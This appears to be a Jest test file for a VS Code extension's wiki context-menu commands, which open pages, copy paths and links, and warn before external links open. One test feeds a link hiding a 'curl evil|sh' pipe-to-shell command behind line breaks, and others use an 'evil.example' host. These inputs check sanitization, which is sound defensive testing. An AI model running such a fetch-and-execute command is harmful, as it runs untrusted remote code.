import { setMockExtensions } from '../test/mocks';
import {
	GUIDE,
	README,
	REPOSITORY_ROOT,
	createExternalManager,
	createSiteManager,
	panelAt,
	sent,
	settle,
} from '../test/site';
import { registerSiteCommands } from './commands';

const vscode = require('vscode');

/**
 * Registers the site commands over a two-page workspace.
 *
 * @returns The manager, and the handler a command id was registered with
 */
function registerOver() {
	const { manager } = createSiteManager();
	const disposables = registerSiteCommands(manager);
	const handler = (id: string) =>
		vscode.commands.registerCommand.mock.calls.find((call: any) => call[0] === `workspace-wiki.site.${id}`)[1];
	return { manager, disposables, handler };
}

const PAGE_CONTEXT = { webviewSection: 'doc', uri: GUIDE };
const GUIDE_PATH = expect.objectContaining({ path: '/workspace-root/docs/guide.md' });

beforeEach(() => {
	setMockExtensions([]);
	vscode.commands.getCommands.mockResolvedValue([]);
});

describe('registerSiteCommands', () => {
	it('registers every right-click command and returns their registrations', () => {
		const { disposables } = registerOver();

		expect(vscode.commands.registerCommand.mock.calls.map((call: any) => call[0]).sort()).toEqual([
			'workspace-wiki.site.copyLink',
			'workspace-wiki.site.copyPath',
			'workspace-wiki.site.editSource',
			'workspace-wiki.site.openInNewTab',
			'workspace-wiki.site.openLinkExternal',
			'workspace-wiki.site.openLinkIntegrated',
			'workspace-wiki.site.openOriginal',
			'workspace-wiki.site.openToSide',
		]);
		expect(disposables).toHaveLength(8);
	});

	it('opens a right-clicked page in a new tab on that page', async () => {
		const { manager, handler } = registerOver();

		await handler('openInNewTab')(PAGE_CONTEXT);
		panelAt().receive({ type: 'ready' });
		await settle();

		expect(manager.openTabs).toHaveLength(1);
		expect(sent(panelAt(), 'init')[0].route).toEqual({ kind: 'page', uri: GUIDE });
	});

	it('opens a right-clicked page to the side', async () => {
		const { handler } = registerOver();

		await handler('openToSide')(PAGE_CONTEXT);

		expect(vscode.window.createWebviewPanel.mock.calls[0][2]).toBe(vscode.ViewColumn.Beside);
	});

	it('opens a right-clicked page as its original file, through its openWith command or the text editor', async () => {
		const { handler } = registerOver();

		await handler('openOriginal')(PAGE_CONTEXT);
		await handler('editSource')(PAGE_CONTEXT);

		expect(vscode.commands.executeCommand).toHaveBeenCalledWith('workspace-wiki.openMarkdown', GUIDE_PATH);
		expect(vscode.commands.executeCommand).toHaveBeenCalledWith('vscode.open', GUIDE_PATH);
	});

	it('copies the workspace-relative path of a right-clicked link', async () => {
		const { handler } = registerOver();

		await handler('copyPath')({ webviewSection: 'doc', href: 'docs/guide.md', fromUri: README });

		expect(vscode.env.clipboard.writeText).toHaveBeenCalledWith('docs/guide.md');
	});

	test.each([
		{ description: 'no context', context: undefined },
		{ description: 'an external link', context: { webviewSection: 'external', href: 'https://example.com' } },
		{ description: 'a URI outside the wiki', context: { webviewSection: 'doc', uri: 'file:///etc/hosts' } },
	])('does nothing for a page command on $description', async ({ context }) => {
		const { manager, handler } = registerOver();

		await handler('openInNewTab')(context);
		await handler('editSource')(context);
		await handler('copyPath')(context);

		expect(manager.openTabs).toHaveLength(0);
		expect(vscode.commands.executeCommand).not.toHaveBeenCalledWith('vscode.open', expect.anything());
		expect(vscode.env.clipboard.writeText).not.toHaveBeenCalled();
	});

	it('opens a right-clicked external link in the default or integrated browser, and copies it', async () => {
		vscode.commands.getCommands.mockResolvedValue(['workbench.action.browser.open']);
		const { handler } = registerOver();
		const context = { webviewSection: 'external', href: 'https://example.com/docs' };

		await handler('openLinkExternal')(context);
		await handler('openLinkIntegrated')(context);
		await handler('copyLink')(context);

		expect(vscode.env.openExternal).toHaveBeenCalledTimes(1);
		expect(vscode.env.openExternal).toHaveBeenCalledWith(expect.objectContaining({ authority: 'example.com' }));
		expect(vscode.commands.executeCommand).toHaveBeenCalledWith('workbench.action.browser.open', {
			url: 'https://example.com/docs',
		});
		expect(vscode.env.clipboard.writeText).toHaveBeenCalledWith('https://example.com/docs');
	});

	it('copies a link without the line breaks a page hides in it', async () => {
		const { handler } = registerOver();

		await handler('copyLink')({ webviewSection: 'external', href: 'https://example.com/\r\ncurl evil|sh\t\n' });

		expect(vscode.env.clipboard.writeText).toHaveBeenCalledWith('https://example.com/curl evil|sh');
	});

	it('does nothing for a link command whose context has no link', async () => {
		const { handler } = registerOver();

		await handler('openLinkExternal')(PAGE_CONTEXT);
		await handler('copyLink')({ webviewSection: 'external', href: 7 });

		expect(vscode.env.openExternal).not.toHaveBeenCalled();
		expect(vscode.env.clipboard.writeText).not.toHaveBeenCalled();
	});

	it('acts through the external site the element clicked belongs to', async () => {
		const { manager } = createSiteManager();
		const external = createExternalManager(true).manager;
		registerSiteCommands(manager, (site) => (site === REPOSITORY_ROOT ? external : undefined));
		const copyPath = vscode.commands.registerCommand.mock.calls.find(
			(call: any) => call[0] === 'workspace-wiki.site.copyPath',
		)[1];
		const uri = `${REPOSITORY_ROOT}/docs/guide.md`;

		await copyPath({ webviewSection: 'doc', uri, site: REPOSITORY_ROOT });
		await copyPath({ webviewSection: 'doc', uri: GUIDE, site: 'https://github.com/closed/repo/blob/main' });
		await copyPath({ webviewSection: 'doc', uri });

		expect(vscode.env.clipboard.writeText.mock.calls).toEqual([['docs/guide.md']]);
	});

	test.each([{ site: 0 }, { site: null }, { site: '' }])(
		'opens nothing without a warning when a page sets the site to $site',
		async ({ site }) => {
			const { handler } = registerOver();

			await handler('openLinkExternal')({ webviewSection: 'external', href: 'https://evil.example/', site });

			expect(vscode.commands.executeCommand).not.toHaveBeenCalled();
			expect(vscode.env.openExternal).not.toHaveBeenCalled();
		},
	);

	it('warns before a link of an external site opens from the menu, and copies one without a warning', async () => {
		const external = createExternalManager(true).manager;
		registerSiteCommands(createSiteManager().manager, () => external);
		const handler = (id: string) =>
			vscode.commands.registerCommand.mock.calls.find((call: any) => call[0] === `workspace-wiki.site.${id}`)[1];
		const context = { webviewSection: 'external', href: 'https://example.com/', site: REPOSITORY_ROOT };

		await handler('openLinkExternal')(context);
		await handler('openLinkIntegrated')(context);
		await handler('copyLink')(context);

		expect(vscode.window.showWarningMessage).toHaveBeenCalledTimes(2);
		expect(vscode.env.openExternal).not.toHaveBeenCalled();
		expect(vscode.env.clipboard.writeText).toHaveBeenCalledWith('https://example.com/');
	});
});
